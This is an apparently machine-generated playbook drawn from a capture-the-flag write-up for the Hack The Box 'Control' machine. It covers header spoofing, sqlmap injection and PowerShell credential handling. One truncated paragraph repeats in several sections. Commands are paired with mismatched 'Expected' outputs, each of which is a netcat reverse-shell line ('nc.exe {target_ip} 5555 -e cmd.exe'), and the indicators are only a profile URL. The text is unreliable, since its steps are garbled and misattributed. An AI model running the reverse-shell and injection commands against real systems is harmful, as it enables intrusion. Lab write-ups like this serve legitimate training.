# CONTROL by Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EECADD30004916FD`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Control/kaosam-Control.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Control/kaosam-Control.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: Let's go to port 80: If we go to inspect the source of the page, we discover these commented "notes": Furthermore, it ’ s not possible to go to the admin section of the site: “Access Denied: Header Missing. Please ensure you go through the proxy to access this page” So, let's try setting through the Burp Suite, the header named X-Forwarded-For: {target_ip}. For this purpose, I installed the extension called "Add Custom Header", find the complete instructions in this link: https://portswigger.net/bappstore/807907f5380c4cb38748ef4fc1d8cdbc Once set correctly, we can access the admin page: With SqlMap, you can try, intercepting the request with Burp and saving it on a fi

## Concept

Port scanning results: Let's go to port 80: If we go to inspect the source of the page, we discover these commented "notes": Furthermore, it ’ s not possible to go to the admin section of the site: “Access Denied: Header Missing. Please ensure you go through the proxy to access this page” So, let's try setting through the Burp Suite, the header named X-Forwarded-For: {target_ip}. For this purpose, I installed the extension called "Add Custom Header", find the complete instructions in this link: https://portswigger.net/bappstore/807907f5380c4cb38748ef4fc1d8cdbc Once set correctly, we can access the admin page: With SqlMap, you can try, intercepting the request with Burp and saving it on a fi

## Objective

Reproduce the documented solution for CONTROL by Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676
- https://www.hackthebox.eu/home/users/profile/149676 (command 2)
- https://www.hackthebox.eu/home/users/profile/149676 (command 3)

## Tools

burpsuite, sqlmap, netcat, file

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: Let's go to port 80: If we go to inspect the source of the page, we discover these commented "notes": Furthermore, it ’ s not possible to go to the admin section of the site: “Access Denied: Header Missing. Please ensure you go through the proxy to access this page” So, let's try setting through the Burp Suite, the header named X-Forwarded-For: {target_ip}. For this purpose, I installed the extension called "Add Custom Header", find the complete instructions in this link:

```bash
sqlmap -r req --all
```

**Expected:** Invoke-Command -ComputerName Fidelity -Credential $credential -
ScriptBlock { C:\test\nc.exe {target_ip} 5555 -e cmd.exe }
...
foreach ($file in $results)
...
{
...
}

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 2)

Port scanning results: Let's go to port 80: If we go to inspect the source of the page, we discover these commented "notes": Furthermore, it ’ s not possible to go to the admin section of the site: “Access Denied: Header Missing. Please ensure you go through the proxy to access this page” So, let's try setting through the Burp Suite, the header named X-Forwarded-For: {target_ip}. For this purpose, I installed the extension called "Add Custom Header", find the complete instructions in this link:

```bash
$user = "Fidelity\\Hector"
```

**Expected:** Invoke-Command -ComputerName Fidelity -Credential $credential -
ScriptBlock { C:\test\nc.exe {target_ip} 5555 -e cmd.exe }
...
foreach ($file in $results)
...
{
...
}

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 3)

Port scanning results: Let's go to port 80: If we go to inspect the source of the page, we discover these commented "notes": Furthermore, it ’ s not possible to go to the admin section of the site: “Access Denied: Header Missing. Please ensure you go through the proxy to access this page” So, let's try setting through the Burp Suite, the header named X-Forwarded-For: {target_ip}. For this purpose, I installed the extension called "Add Custom Header", find the complete instructions in this link:

```bash
$password = <REDACTED_SECRET>"
```

**Expected:** Invoke-Command -ComputerName Fidelity -Credential $credential -
ScriptBlock { C:\test\nc.exe {target_ip} 5555 -e cmd.exe }
...
foreach ($file in $results)
...
{
...
}

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Control/kaosam-Control.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Control/kaosam-Control.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
